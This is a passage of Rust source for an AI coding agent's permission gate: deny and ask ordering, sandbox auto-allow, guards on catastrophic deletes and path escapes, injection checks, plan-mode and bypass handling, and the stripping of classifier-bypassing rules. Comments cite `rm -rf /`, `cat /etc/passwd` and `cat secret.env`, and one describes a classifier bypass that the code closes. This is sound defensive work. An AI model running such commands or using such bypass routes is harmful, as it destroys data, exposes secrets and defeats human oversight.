        //     (`<project-root>/.lingxi/plans`) sits under `.lingxi`, one of the
        //     protected components. Without this the plan-mode reminder tells
        //     the model to write a file the gate then prompts on every time.
        //     `includeWorkshopDoc` is `permissionMode === "plan"` for writes and
        //     always true for reads, exactly as the two call sites pass it.
        if let Some(plan_files) = self.plan_files.as_ref() {
            let kind = file_tool_kind(tool_name);
            let carve_out = match kind {
                FileToolKind::Editor => Some((true, mode == PermissionMode::Plan)),
                FileToolKind::Reader => Some((false, true)),
                FileToolKind::NonFile => None,
            };
            if let (Some((writing, include_workshop_doc)), Some(roots)) =
                (carve_out, self.roots.as_ref())
            {
                if let Some(path) = input_path_for_tool(tool_name, input, roots) {
                    if plan_files.matches(
                        std::path::Path::new(path.as_ref()),
                        Some(roots.cwd.as_path()),
                        include_workshop_doc,
                    ) {
                        return allow_plan_file(writing);
                    }
                }
            }
        }
        // Over-length Bash input cannot be statically validated by the 10k
        // UTF-16-unit parser path, so it must force an Ask before any
        // allow-like shortcut (tool-wide/exact allow, sandbox auto-allow,
        // read-only, mode auto-allow).
        if let Some(ask) = Self::shell_overlength_bash_ask(tool_name, input) {
            *origin = ShellDecisionOrigin::WholeCommand;
            return ask;
        }
        // BYPASS-01 / ALLOWOVER-01: every guard ASK below is routed through
        // `resolve_guard_ask`, which (1) lets bypassPermissions suppress a
        // type-`other` guard ask (returning allow), (2) lets a tool-wide allow
        // rule override a type-`other` guard ask (`nes`), and (3) preserves the
        // dangerous-removal SafetyCheck asks against BOTH. Guard DENYs pass
        // through unchanged.
        let bypass = !tool_local_only && self.bypass_active(mode);
        let guard_sources: &[PermissionRuleSource] = if tool_local_only { &[] } else { &sources };
        #[cfg(feature = "bash-ast")]
        if let Some(ask) =
            Self::shell_dangerous_rm_variable_ask(tool_name, input, bash_ast.as_ref())
        {
            return self.resolve_guard_ask(ask, bypass, mode, guard_sources, tool_name);
        }
        // 1f. CATASTROPHIC REMOVAL FORCED-ASK. This must run before every
        // allow-like shortcut, including sandbox auto-allow and exact allow:
        // removing `/`, `$HOME`, a root child, or the workspace is destructive
        // even if the command is hidden inside `$()`, backticks, or process
        // substitution.
        if let Some(roots) = self.roots.as_ref() {
            if shell_command::is_shell_tool(tool_name) {
                if let Some(command) = shell_command::command_from_input(input) {
                    if let Some(danger) = self.dangerous_removal(command, roots) {
                        *origin = ShellDecisionOrigin::WholeCommand;
                        return self.resolve_guard_ask(
                            ask_dangerous_removal(tool_name, danger),
                            bypass,
                            mode,
                            guard_sources,
                            tool_name,
                        );
                    }
                }
            }
        }
        // 1d. SANDBOX AUTO-ALLOW (claude-code `bashToolHasPermission`'s
        //     sandbox branch, `bashPermissions.ts:1829-1843` + `checkSandboxAutoAllow`).
        //     When sandboxing is enabled AND `autoAllowBashIfSandboxed` (default
        //     true) AND the command WOULD be sandboxed (`shouldUseSandbox`), a
        //     command that matched NO explicit deny/ask rule is auto-allowed —
        //     the sandbox is the safety boundary, not the prompt. ORDER: this
        //     runs AFTER the deny/ask walks (so explicit deny/ask rules still
        //     win — TS `checkSandboxAutoAllow` itself re-checks deny/ask on the
        //     full command + every subcommand before allowing; here those rules
        //     already short-circuited above) and AFTER the catastrophic removal
        //     guard above so a sandbox cannot auto-approve destructive deletes.
        //     Gated
        //     on [`Self::sandbox_runtime`]: `None` (the default) ⇒ no-op, so
        //     behavior is unchanged when absent.
        // PERM-SBX-WOG-02: on the too-complex/parse-abort branch this runs the
        // strict WOg gate instead of the permissive BAu check (BAu XOR WOg);
        // a normally-parsed command keeps the current BAu behavior.
        if mode != PermissionMode::Plan
            && self.shell_sandbox_auto_allows_decision(
                tool_name,
                input,
                #[cfg(feature = "bash-ast")]
                bash_ast.as_ref(),
            )
        {
            *origin = ShellDecisionOrigin::WholeCommand;
            return allow_sandbox_auto();
        }
        // 2. Path containment guards. The catastrophic removal guard used to
        //    live here; it now runs before sandbox auto-allow so substitutions
        //    and direct `rm` receive the same forced-ask protection.
        if let Some(roots) = self.roots.as_ref() {
            // PowerShell path containment (claude-code `validatePowerShellCommandPaths`
            // via a `pwsh` parse). Runs INSTEAD of the bash guards below — those
            // parse bash syntax and don't apply to cmdlets. Passthrough (falls
            // through to the normal flow) when no parser is wired / `pwsh` is
            // absent / the command doesn't parse — matching claude-code.
            if tool_name == "PowerShell" {
                if let Some(command) = shell_command::command_from_input(input) {
                    if let Some(result) = self.check_powershell_containment(command, roots, mode) {
                        return self.resolve_guard_ask(
                            result,
                            bypass,
                            mode,
                            guard_sources,
                            tool_name,
                        );
                    }
                }
            } else if shell_command::is_shell_tool(tool_name) {
                if let Some(command) = shell_command::command_from_input(input) {
                    // 2b. Bash path-constraint guard (claude-code `checkPathConstraints`,
                    //     `BashTool/pathValidation.ts:1013`). A bash command that writes
                    //     (output redirection), `cd`s, or uses process substitution to
                    //     touch a path OUTSIDE the allowed working dirs (cwd +
                    //     `additional_working_dirs`) ALWAYS asks — even past a matching
                    //     allow rule, matching the TS `behavior: 'ask'` return. Shares the
                    //     dangerous-removal slot (after deny/ask walks, before the allow
                    //     walk, roots- + shell-gated). The `astCommands` branch is dropped
                    //     in favor of the `split_command` path (documented in
                    //     `path_constraints`).
                    // 2b-deny. Output-redirect target vs `Edit(...)` DENY rule
                    //     (claude-code `EUr`→`Ptt`, the `create`-op deny walk that
                    //     runs BEFORE the containment ask). A redirect whose
                    //     resolved target matches an Edit-deny rule is DENIED (not
                    //     asked), e.g. `echo x > denied.txt` under `deny:[Edit(denied.txt)]`.
                    //     (The read-op command-path deny walk — `cat secret.env` vs
                    //     `Read(secret.env)` — needs the PATH_EXTRACTORS op split and
                    //     is a documented follow-up.)
                    // a6t checks interpreter stdin before any per-path or
                    // child decisions. Preserve that whole-command cB verdict.
                    if self.block_reads_outside_working_directories {
                        if let Some(ask) =
                            crate::command_path_containment::check_code_on_stdin_read_block(command)
                        {
                            *origin = ShellDecisionOrigin::WholeCommand;
                            return self.resolve_guard_ask(
                                ask_path_constraint(tool_name, ask),
                                bypass,
                                mode,
                                guard_sources,
                                tool_name,
                            );
                        }
                    }
                    if let Some(deny) =
                        self.output_redirect_deny(&sources, tool_name, command, roots)
                    {
                        return deny;
                    }
                    if let Some(deny) =
                        self.input_redirect_deny(&sources, tool_name, command, roots)
                    {
                        return deny;
                    }
                    // 2b-deny(read/cmd). PATH-01: a COMMAND-PATH target matching a
                    //     Read-deny (read op) / Edit-deny (write/create op) CONTENT
                    //     rule is DENIED (claude-code `EUr`→`Ptt` returns a
                    //     rule-typed deny that `yPg` surfaces as `behavior:"deny"`)
                    //     — e.g. `cat secret.env` under `deny:["Read(secret.env)"]`
                    //     even inside cwd. Runs before the containment ask (deny
                    //     beats ask) and is bypass-immune (a deny short-circuits
                    //     before the mode layer in CC).
                    if let Some(deny) = self.command_path_deny(&sources, tool_name, command, roots)
                    {
                        return deny;
                    }
                    // Under the read block the cd target is validated against
                    // `mEt` (project-settings dirs excluded) — see `ppo`.
                    let read_block_dirs = self
                        .block_reads_outside_working_directories
                        .then(|| self.read_block_working_dirs(roots));
                    let (start, additional) = self.shell_roots(roots);
                    if let Some(ask) = crate::path_constraints::check_path_constraints(
                        command,
                        &start,
                        &additional,
                        read_block_dirs.as_deref(),
                    ) {
                        return self.resolve_guard_ask(
                            ask_path_constraint(tool_name, ask),
                            bypass,
                            mode,
                            guard_sources,
                            tool_name,
                        );
                    }
                    // 2b'. Per-command PATH CONTAINMENT (claude-code
                    //      `validateCommandPaths` + `PATH_EXTRACTORS`, run per
                    //      subcommand by `checkPathConstraints`,
                    //      `BashTool/pathValidation.ts:603/190-552`, wired at
                    //      `bashPermissions.ts:1106-1122`). Sibling of the
                    //      redirection/`cd` guard above: it covers the POSITIONAL
                    //      FILE ARGUMENTS of ~31 path-taking commands
                    //      (cat/head/grep/find/mv/cp/touch/sed/`git diff
                    //      --no-index`/…), so `cat /etc/passwd` (cwd `/proj/work`)
                    //      ASKS even past a matching `Bash(cat:*)` allow rule —
                    //      and past an EXACT `Bash(cat /etc/passwd)` rule, since
                    //      this runs BEFORE the `shell_exact_allow` short-circuit
                    //      (2c-exact) and the allow walk (step 3), exactly as TS
                    //      runs `validateCommandPaths` (step 3) ahead of the
                    //      exact-match-allow (step 4) and prefix-allow (step 5).
                    //      Shares this slot (after deny/ask, before exact/allow,
                    //      roots- + shell-gated) and the byte-locked ask path.
                    if let Some(ask) =
                        crate::command_path_containment::check_command_path_containment_with_read_denies(
                            command,
                            &start,
                            &additional,
                            self.block_reads_outside_working_directories
                                .then(|| self.read_block_working_dirs(roots))
                                .as_deref(),
                            self.native_read_deny_rules_active(),
                        )
                    {
                        return self.resolve_guard_ask(
                            ask_path_constraint(tool_name, ask),
                            bypass,
                            mode,
                            guard_sources,
                            tool_name,
                        );
                    }
                }
            }
        }
        // 2c. BASH COMMAND-INJECTION SAFETY (claude-code `bashCommandIsSafe`,
        //     `bashSecurity.ts`'s legacy `bashCommandIsSafe_DEPRECATED` battery,
        //     wired at `bashPermissions.ts:1217-1239` inside
        //     `checkCommandAndSuggestRules`). In the external build tree-sitter is
        //     OFF, so `astParseSucceeded` is false and this validator chain ALWAYS
        //     runs. It scans the full command with ~23 validators (substitution,
        //     IFS injection, ANSI-C/locale quoting, backtick/`$()`, CR/newline,
        //     unicode whitespace, brace expansion, zsh `zmodload`,
        //     comment-quote-desync, …) and ASKS on the FIRST detection.
        //
        //     PRECEDENCE (1:1 with TS `checkCommandAndSuggestRules`): explicit
        //     DENY and ASK rules already short-circuited above (TS step 2a). The
        //     safety check runs BEFORE the allow walk below (TS step 4) — so an
        //     explicit ALLOW rule does NOT override a safety-ask (TS runs
        //     `bashCommandIsSafe` at step 3, ahead of the allow return at step 4).
        //     Placed AFTER the sandbox-auto-allow (1d) and the dangerous-removal /
        //     path-constraint guards (2/2b) — a sandbox-auto-allowed command never
        //     reaches the per-subcommand safety inner in TS.
        //
        //     The check is shell-tool only. Tagged
        //     [`PermissionDecisionReason::SafetyCheck`] (TS `type: 'other'`
        //     carrying the validator message; `classifier_approvable` true since
        //     the TS flow attaches a pending classifier check). SAFETY: this can
        //     only make the gate STRICTER (more asks); it never downgrades a deny
        //     and never touches non-shell tools. PER-SUBCOMMAND (1:1 with TS):
        //     the split + redirect-strip + battery lives in
        //     [`Self::shell_bash_safety_ask`].
        //
        // 2c-exact. EXACT-MATCH ALLOW SHORT-CIRCUIT (claude-code
        //     `bashToolCheckExactMatchPermission`, wired as step 1 of
        //     `checkCommandAndSuggestRules`, `bashPermissions.ts:1190-1197`). An
        //     EXACT allow rule — the WHOLE trimmed command equals the rule content
        //     (an `Bash(cmd)` rule, or a `Bash(prefix:*)` rule whose bare prefix
        //     equals the full command) — short-circuits to ALLOW at the very top
        //     of the TS flow, BEFORE the command-injection safety battery (TS step
        //     3). So a command the user EXPLICITLY allowed 1:1 is allowed without a
        //     safety re-ask. This is the EXACT case ONLY: a PREFIX allow rule does
        //     NOT bypass safety (TS returns the prefix-allow at step 4, AFTER the
        //     step-3 safety check), so the 2c safety layer below stays AHEAD of the
        //     `shell_allow` prefix/aggregation walk. Deny/ask (exact or prefix) and
        //     the dangerous-removal / path-constraint guards already short-circuited
        //     above, matching TS where exact-deny/ask (step 1 of
        //     `bashToolCheckExactMatchPermission`) precede the exact-allow return.
        //     Shell-tool + roots-gated, consistent with the rest of the shell
        //     content matching. Reuses [`shell_command::command_exact_allowed`]
        //     (the `matchMode: 'exact'` arm of `filterRulesByContentsMatchingInput`).
        if self.roots.is_some() && shell_command::is_shell_tool(tool_name) {
            if let Some(rule) = self.shell_exact_allow(tool_name, input, &sources, mode) {
                *origin = ShellDecisionOrigin::WholeCommand;
                return allow_with_rule(rule);
            }
        }
        if let Some(ask) = self.shell_bash_safety_ask(
            tool_name,
            input,
            #[cfg(feature = "bash-ast")]
            bash_ast.as_ref(),
        ) {
            *origin = ShellDecisionOrigin::WholeCommand;
            return self.resolve_guard_ask(ask, bypass, mode, guard_sources, tool_name);
        }
        // Plan permits its own plan file above. Other editor calls require a
        // fresh approval, even when an existing allow rule matches the path.
        if mode == PermissionMode::Plan
            && file_tool_kind(tool_name) == FileToolKind::Editor
            && !SCOPED_EDITOR
                .try_with(|(name, checked)| name == tool_name && checked == input)
                .unwrap_or(false)
        {
            let path = self
                .roots
                .as_ref()
                .and_then(|roots| input_path_for_tool(tool_name, input, roots));
            return if bypass {
                allow_with_mode(mode)
            } else {
                ask_plan_mutation(tool_name, path.as_deref())
            };
        }
        // 3. Allow. Shell tools need compound aggregation (a single allow rule
        //    matching ONE subcommand must not allow a whole compound command),
        //    so they take a dedicated path rather than the per-rule walk.
        if self.roots.is_some() && shell_command::is_shell_tool(tool_name) {
            if let Some(rule) = self.shell_allow(tool_name, input, &sources, mode, tool_local_only)
            {
                if rule.value.rule_content.is_none() {
                    *origin = ShellDecisionOrigin::WholeCommand;
                }
                return allow_with_rule(rule);
            }
        } else {
            for src in &sources {
                if let Some(rules) = self.allow_rules.get(src) {
                    if let Some(rule) = decide_in_source(rules, |r| {
                        if self.rule_is_available_in_mode(r, mode)
                            && (!tool_local_only || r.value.rule_content.is_some())
                        {
                            self.rule_match_kind(r, tool_name, input)
                        } else {
                            RulePatternMatch::NoMatch
                        }
                    }) {
                        // Read inside an allowed working directory already has mode
                        // permission. A scoped CLI grant adds no authority there.
                        // Keep whole-tool grants and out-of-tree grants attributed
                        // to their rules. This only labels an existing allow.
                        if tool_name == "Read"
                            && rule.source == PermissionRuleSource::CliArg
                            && rule.value.rule_content.is_some()
                            && self.roots.as_ref().is_some_and(|roots| {
                                input_path_for_tool(tool_name, input, roots).is_some_and(|path| {
                                    path_in_allowed_working_path(
                                        Path::new(path.as_ref()),
                                        &self.all_working_dirs(roots),
                                        roots,
                                    )
                                })
                            })
                        {
                            return allow_with_mode(mode);
                        }
                        return allow_with_rule(rule);
                    }
                }
            }
        }
        // 3-sed. SED CONSTRAINTS (claude-code `checkSedConstraints`, TS step 5b,
        //     `bashPermissions.ts:1142-1146`). Runs in EVERY mode (not just
        //     `AcceptEdits`): each `sed` subcommand is checked against the sed
        //     allowlist — with file-writes permitted only in `AcceptEdits` — and
        //     a sed the allowlist rejects (dangerous op, or an in-place write
        //     outside the working dirs, or any in-place edit when NOT in
        //     `AcceptEdits`) ASKS with the byte-locked sed message. ORDER (1:1
        //     with TS): AFTER the allow walk (step 5 — an explicit `Bash(sed:*)`
        //     allow rule already returned above) and BEFORE the mode auto-allow
        //     (step 6) + read-only allow (step 7). A `Safe` verdict contributes
        //     nothing here (falls through to the mode / read-only layers, exactly
        //     like a TS `passthrough`). Requires [`Self::roots`] for the in-place
        //     containment check; without roots the sed layer is skipped
        //     (consistent with the other shell guards).
        if let Some(ask) = self.shell_sed_constraint_ask(tool_name, input, mode) {
            return self.resolve_guard_ask(ask, bypass, mode, guard_sources, tool_name);
        }
        // 3a. AcceptEdits working-dir auto-allow (claude-code `checkWritePermissionForTool`
        //     step 3, `filesystem.ts:1360-1375`). In `AcceptEdits` mode an EDITOR
        //     tool whose target path (a) passes the auto-edit safety guard
        //     (`checkPathSafetyForAutoEdit`, Batch 2 — runs FIRST at `:1242`+, so
        //     `.git`/`.claude`/dangerous/suspicious-Windows paths fall through to
        //     ask) AND (b) lives inside an allowed working dir (cwd +
        //     `additional_working_dirs`, `allWorkingDirectories` `:667-674`) is
        //     auto-allowed with a `mode` reason. This runs AFTER the deny/ask/allow
        //     walks (so explicit deny/ask rules still win — preserved by ordering)
        //     and BEFORE the generic mode fallback. On any failure the branch is
        //     simply not taken and control falls through to the `AcceptEdits`-mode
        //     ask below. Requires [`Self::roots`] (the working-dir set is derived
        //     from `roots.cwd`).
        if mode == PermissionMode::AcceptEdits && file_tool_kind(tool_name) == FileToolKind::Editor
        {
            if let Some(roots) = self.roots.as_ref() {
                if let Some(raw_path) = input_path_for_tool(tool_name, input, roots) {
                    // Safety guard runs first (Batch 2). Only a `Safe` verdict may
                    // be auto-allowed; an `Unsafe` path falls through to ask.
                    if check_path_safety_for_auto_edit(&raw_path, roots) == AutoEditSafety::Safe {
                        // Working-dir set = cwd + additional dirs (`allWorkingDirectories`).
                        let working_dirs = self.all_working_dirs(roots);
                        if path_in_allowed_working_path(
                            Path::new(raw_path.as_ref()),
                            &working_dirs,
                            roots,
                        ) {
                            return allow_with_mode(PermissionMode::AcceptEdits);
                        }
                    }
                }
            }
        }
        // 3a-bash. AcceptEdits bash auto-allow (claude-code `checkPermissionMode`
        //     + `ACCEPT_EDITS_ALLOWED_COMMANDS`, `BashTool/modeValidation.ts`,
        //     wired at `bashPermissions.ts:1142-1151`: sed-constraints THEN mode
        //     auto-allow). Sibling of the editor-tool branch above: in `AcceptEdits`
        //     mode a SHELL command auto-allows with a `mode` reason when EVERY
        //     subcommand's base command is in [`ACCEPT_EDITS_ALLOWED_COMMANDS`] —
        //     EXCEPT `sed`, which auto-allows only when its
        //     [`crate::sed_validation::sed_auto_allow_verdict`] is `Safe` (a
        //     dangerous or out-of-workdir in-place sed falls through to ask, 1:1
        //     with the TS `checkSedConstraints` step running BEFORE the mode
        //     auto-allow). ORDER: this runs AFTER the dangerous-removal (step 2)
        //     and path-constraint (step 2b) guards — which already returned an ask
        //     for `rm -rf /` / out-of-workdir redirects+cd — so it NEVER bypasses
        //     them. Requires [`Self::roots`] for the sed containment check (the
        //     working-dir set is derived from `roots.cwd` + additional dirs).
        if mode == PermissionMode::AcceptEdits && shell_command::is_shell_tool(tool_name) {
            if let Some(roots) = self.roots.as_ref() {
                if let Some(command) = shell_command::command_from_input(input) {
                    if let Some(result) = self.accept_edits_bash_auto_allow(command, roots) {
                        return result;
                    }
                }
            }
        }
        // 3c. READ-ONLY ALLOW (claude-code `bashToolHasPermission` step 7,
        //     `bashPermissions.ts:1154-1166`: `BashTool.isReadOnly(input)` →
        //     `checkReadOnlyConstraints` → allow with `decisionReason.type:
        //     'other', reason: 'Read-only command is allowed'`). A shell command
        //     whose EVERY subcommand is read-only ([`crate::read_only_command::command_is_read_only`])
        //     and that matched no deny/ask rule, no path-constraint / dangerous
        //     guard, and no allow rule is auto-allowed — the gate need not prompt
        //     for a `cat`/`ls`/`grep`. ORDER (1:1 with TS): AFTER the sed
        //     constraints (step 5b) and the mode auto-allow (step 6) and BEFORE
        //     the generic passthrough→ask (step 8). Placed ahead of the Plan
        //     backstop so a read-only command is allowed even in `Plan` mode (TS
        //     `checkReadOnlyConstraints` returns allow regardless of mode). The
        //     read-only inference is roots-independent (a pure command-shape
        //     check), so it runs whether or not [`Self::roots`] is set — but the
        //     path-constraint guard above (roots-gated) already pre-empted any
        //     out-of-workdir write, so this never auto-allows an escape.
        if Self::shell_is_read_only(tool_name, input) {
            return allow_read_only();
        }
        // 3d. COMPOUND-COMMAND ALLOW COMPOSITION (claude-code
        //     `bashToolHasPermission`'s per-subcommand `.every(_ => _.behavior
        //     === 'allow')`, `bashPermissions.ts:2239-2385`). TS maps EACH
        //     subcommand of a compound through `bashToolCheckPermission` and
        //     allows the whole command iff EVERY subcommand independently reaches
        //     an `allow` — where a subcommand may allow via an allow RULE (step
        //     4/5), the `AcceptEdits` mode auto-allow (step 6), OR the read-only
        //     inference (step 7, `BashTool.isReadOnly`). The two homogeneous
        //     layers above cover only the all-rule (`shell_allow`, step 3) and
        //     all-read-only (`shell_is_read_only`, step 3c) cases; a MIXED
        //     compound — e.g. `gh pr view … || true`, a rule-allowed `gh pr view`
        //     next to a read-only `true` — matched NEITHER and fell through to
        //     the mode ask. This layer composes them PER-SUBCOMMAND so the mixed
        //     compound is allowed, matching TS. ORDER (1:1 with TS): AFTER the
        //     read-only layer (a fully-read-only command already returned) and
        //     BEFORE the Plan backstop / mode fallback. Deny/ask rules and the
        //     dangerous/path/safety/sed guards already ran on the whole command
        //     above (TS's per-subcommand deny/ask short-circuited via those same
        //     walks), so only the ALLOW side per subcommand remains to confirm —
        //     it can never over-allow a writer or a denied subcommand.
        if let Some(result) = self.shell_compound_allow(tool_name, input, &sources, mode) {
            return result;
        }
        // .270 CronDelete/CronList inherit At's tool-local allow. Creation
        // and dynamic wakeups allow outside Auto; Auto's passthrough must
        // continue to the classifier. Explicit rules already ran above.
        if matches!(tool_name, "CronDelete" | "CronList")
            || (matches!(tool_name, "CronCreate" | "ScheduleWakeup")
                && mode != PermissionMode::Auto
                // The gate's acceptEdits SIMULATION runs this walk under
                // `AcceptEdits` while the session is in `Auto`. Without this
                // conjunct the simulation hands back the very allow the line
                // above withholds, and the probe waves both loop tools past the
                // classifier — the exact bypass this carve-out exists to stop.
                && !self.apply_auto_mode_restrictions)
        {
            return PermissionResult::Allow {
                reason: PermissionDecisionReason::Other {
                    reason: "Scheduled task tool permits this permission mode".into(),
                },
                updated_input: None,
                update_destination: None,
                metadata: PermissionMetadata::default(),
            };
        }
        // 3b. Plan-mode mutation backstop (claude-code `prepareContextForPlanMode`,
        //     `permissionSetup.ts:1462-1500`). In `Plan` mode, the primary
        //     enforcement is that mutating tools are NOT advertised on the wire
        //     (a conversation-layer concern, out of scope here); this is the
        //     permission-layer backstop for non-editor tools. A tool that is NOT on the read-only /
        //     planning-safe allowlist ([`crate::mode_policy::is_plan_safe_tool`],
        //     the external `SAFE_YOLO_ALLOWLISTED_TOOLS` subset) and that no
        //     allow rule matched is treated as a state mutation and ASKED about
        //     (NOT denied — matching TS, the user may approve and thereby exit
        //     plan-mode constraints). Deny/ask rules and explicit allow rules
        //     already ran above. Plan-safe tools fall
        //     through to the generic mode fallback below (and the gate's
        //     read-only auto-allow), keeping their existing path.
        // PERM.4 — Plan-mode bypass (claude-code `permissions.ts:1268-1281`,
        //     `shouldBypassPermissions`). A `Plan` session that ORIGINALLY had
        //     `BypassPermissions` available ([`Self::bypass_permissions_available`],
        //     TS `isBypassPermissionsModeAvailable`) bypasses permissions just like
        //     `BypassPermissions` mode — the tool is ALLOWED, tagged `Plan` (1:1
        //     with TS `decisionReason: { type: 'mode', mode: 'plan' }`). It runs
        //     AFTER the deny/ask/safety walks above (which already returned), so
        //     deny rules, ask rules, and the dangerous-removal / path-constraint /
        //     sed asks stay bypass-immune — matching the TS step order (1a deny,
        //     1d ask, 1g safety all precede the 2a bypass). Subject to the same
        //     killswitch override as `BypassPermissions`.
        // `zj(D, M.isBypassPermissionsModeAvailable)` = `D==="plan" &&
        // available===true && !Ae()`, where `Ae()` is `!isInteractive()`.
        // ⚠️ The `!bypass_killswitch_active` conjunct is this port's own, and is
        // KEPT: upstream's `zj` does not consult the killswitch here (only the
        // Shift+Tab cycle's `oKe` does, as `!bS()`), so dropping it to match
        // byte-for-byte would REOPEN the plan bypass on a session whose
        // administrator disabled bypass mode. A strictly-narrowing divergence,
        // recorded rather than removed.
        if !tool_local_only
            && mode == PermissionMode::Plan
            && self.bypass_permissions_available
            && self.interactive_session
            && !self.bypass_killswitch_active
        {
            return allow_with_mode(PermissionMode::Plan);
        }
        let bash_command = if matches!(tool_name, "Bash" | "Shell") {
            shell_command::command_from_input(input)
        } else {
            None
        };
        if mode == PermissionMode::Plan
            && bash_command.is_none()
            && !tool_local_only
            && !crate::mode_policy::is_plan_safe_tool(tool_name)
        {
            return ask_plan_mutation(tool_name, None);
        }
        // 4. Mode fallback. `DontAsk` falls through to the generic mode ask here;
        //    the `ask`→`deny` conversion (PERM.1) is applied last in
        //    [`Self::authorize`], so read-only tools are not over-denied.
        *origin = ShellDecisionOrigin::ModeFallback;
        match mode {
            PermissionMode::BypassPermissions
                if !tool_local_only && !self.bypass_killswitch_active =>
            {
                allow_with_mode(PermissionMode::BypassPermissions)
            }
            _ => ask_with_mode(mode, tool_name, bash_command),
        }
    }

    /// Strip every ALLOW rule that would bypass the auto-mode classifier (e.g.
    /// `Bash(python:*)`, `Agent(*)`, `PowerShell(iex:*)`), stashing the removed
    /// rules in [`Self::stripped_dangerous`] so [`Self::restore_dangerous`] can
    /// re-add them verbatim. 1:1 with `stripDangerousPermissionsForAutoMode`
    /// (`permissionSetup.ts:510-553`): the predicate is
    /// [`crate::dangerous_perms::is_dangerous_classifier_permission`].
    ///
    /// Deny/ask rules are never touched (only allow rules can auto-allow an
    /// arbitrary-code command ahead of the classifier). Idempotent in spirit but
    /// NOT a no-op on a fresh strip — call [`Self::restore_dangerous`] before
    /// re-stripping to avoid stacking the stash. (The mode-transition driver
    /// [`Self::set_mode`] guarantees a strip is always paired with a restore.)
    ///
    /// This changes which rules can grant the call before the live gate asks
    /// its classifier; the classifier itself remains a gate/host concern.
    pub fn strip_dangerous_for_auto(&mut self) {
        for (&source, rules) in &mut self.allow_rules {
            // Record each dangerous rule's ORIGINAL index within this bucket, then
            // restore re-inserts in ascending original-index order — which exactly
            // reconstructs the pre-strip vec (a removed slot's gap is re-filled
            // before any later removed slot is, so indices stay valid).
            let mut kept = Vec::with_capacity(rules.len());
            for (orig_idx, rule) in std::mem::take(rules).into_iter().enumerate() {
                if crate::dangerous_perms::is_dangerous_classifier_permission_with_flag(
                    &rule.value.tool_name,
                    &rule.value.rule_content,
                    self.classify_all_shell,
                ) {
                    // AUTO-06: mirror CC's per-rule strip log
                    // `Ignoring dangerous permission ${ruleDisplay} from
                    // ${sourceDisplay} (bypasses classifier)` (`SX`).
                    tracing::debug!(
                        "Ignoring dangerous permission {} from {} (bypasses classifier)",
                        rule.value.to_rule_string(),
                        crate::shadow::format_source(source),
                    );
                    self.stripped_dangerous.push(rule);
                    self.stripped_positions.push((source, orig_idx));
                } else {
                    kept.push(rule);
                }
            }
            *rules = kept;
        }
    }

    /// Re-add every allow rule previously stashed by
    /// [`Self::strip_dangerous_for_auto`] at its original bucket position, then
    /// clear the stash so a second call is a no-op. 1:1 with
    /// `restoreDangerousPermissions` (`permissionSetup.ts:561-579`). Exact
    /// inverse of a strip: `strip → restore` returns [`Self::allow_rules`] to its
    /// pre-strip contents (positions included — see [`Self::stripped_positions`]).
    pub fn restore_dangerous(&mut self) {
        let rules = std::mem::take(&mut self.stripped_dangerous);
        let positions = std::mem::take(&mut self.stripped_positions);
        // Re-insert in ascending recorded-index order so each rule lands back in
        // the same slot it was removed from (strip recorded indices in this order).
        for (rule, (source, idx)) in rules.into_iter().zip(positions) {
            let bucket = self.allow_rules.entry(source).or_default();
            let at = idx.min(bucket.len());
            bucket.insert(at, rule);
        }
    }

    /// Transition the active mode, running the auto-mode strip/restore
    /// side-effects. 1:1 with the strip/restore arms of `transitionPermissionMode`
    /// (`permissionSetup.ts:597-646`, the `:627-637` block):
    ///
    /// - entering `Auto` (from a non-Auto mode) → [`Self::strip_dangerous_for_auto`];
    /// - leaving `Auto` (to a non-Auto mode) → [`Self::restore_dangerous`].
    ///
    /// `to == from` is a no-op (matches the TS `fromMode === toMode` guard).
    /// The Plan-mode attachment and classifier-gate side-effects from TS are out
    /// of scope here (Plan is Batch 3; the LLM classifier is the stubbed Batch 6
    /// non-goal). Strip/restore is behavior-neutral on [`Self::authorize`] until
    /// Auto's classifier is wired, so this is safe to call now.
    pub fn set_mode(&mut self, to: PermissionMode) {
        let from = self.mode;
        if from == to {
            return;
        }
        if to == PermissionMode::Auto && from != PermissionMode::Auto {
            self.strip_dangerous_for_auto();
        } else if from == PermissionMode::Auto && to != PermissionMode::Auto {
            self.restore_dangerous();
        }
        self.mode = to;
    }

    /// Does `rule` apply to a call of `tool_name` with `input`?
    ///
    /// - No [`Self::roots`] → phase-2 verbatim: exact tool-name match (content
    ///   ignored). Preserves all pre-3a behavior and tests.
    /// - TOOL-WIDE rule (`rule_content == None`) → exact tool-name match
    ///   (claude-code `toolMatchesRule`; MCP server-level wildcard is not
    ///   modeled — phase-2 parity).
    /// - CONTENT rule on a NON-file tool → exact tool-name match (3a-bash
    ///   deferral: `Bash`/`WebFetch` content still matches tool-wide).
    /// - CONTENT rule on a file tool → group + path match:
    ///   - editor tool consults `Edit`-named rules;
    ///   - reader tool consults `Read`-named rules, plus `Edit`-named rules
    ///     with `Allow` behavior (edit-allow ⇒ read-allow). An `Edit`-named
    ///     DENY rule never blocks a read (claude-code `checkRead` only consults
    ///     `read` deny rules) — the `behavior == Allow` clause enforces this
    ///     because deny rules are only ever evaluated from the deny bucket.
    fn rule_match_kind(
        &self,
        rule: &PermissionRule,
        tool_name: &str,
        input: &Utf16JsonProjection,
    ) -> RulePatternMatch {
        self.rule_match_kind_with_shell_ast(rule, tool_name, input, &[])
    }

    fn rule_match_kind_with_shell_ast(
        &self,
        rule: &PermissionRule,
        tool_name: &str,
        input: &Utf16JsonProjection,
        shell_ast_candidates: &[String],
    ) -> RulePatternMatch {
        if rule.behavior != PermissionBehavior::Allow {
            for alias in self.mcp_deny_aliases.get(tool_name).into_iter().flatten() {
                let matched =
                    self.rule_match_kind_for_candidate(rule, alias, input, shell_ast_candidates);
                if matched != RulePatternMatch::NoMatch {
                    return matched;
                }
            }
        }
        self.rule_match_kind_for_candidate(rule, tool_name, input, shell_ast_candidates)
    }

    fn rule_match_kind_for_candidate(
        &self,
        rule: &PermissionRule,
        tool_name: &str,
        input: &Utf16JsonProjection,
        shell_ast_candidates: &[String],
    ) -> RulePatternMatch {
        let Some(roots) = self.roots.as_ref() else {
            // No roots → phase-2: file/shell content is ignored (matched
            // tool-wide). Tool-wide rules (`rule_content == None`) honor the
            // MCP server-level prefix match (PERM.2, claude-code
            // `toolMatchesRule`); content rules keep the phase-2 exact
            // tool-name match.
            if rule.value.rule_content.is_some() && rule.value.rule_content_text().is_none() {
                // Keep exact Source rule text from being treated as a broad
                // tool-wide grant by the legacy no-roots path. UTF-16 matching
                // for these path/command rules is handled by the source-aware
                // matcher when available; unsupported rule forms fail closed.
                return RulePatternMatch::NoMatch;
            }
            return kind(if rule.value.rule_content.is_none() {
                self.native_tool_wide_rule_matches(rule, tool_name)
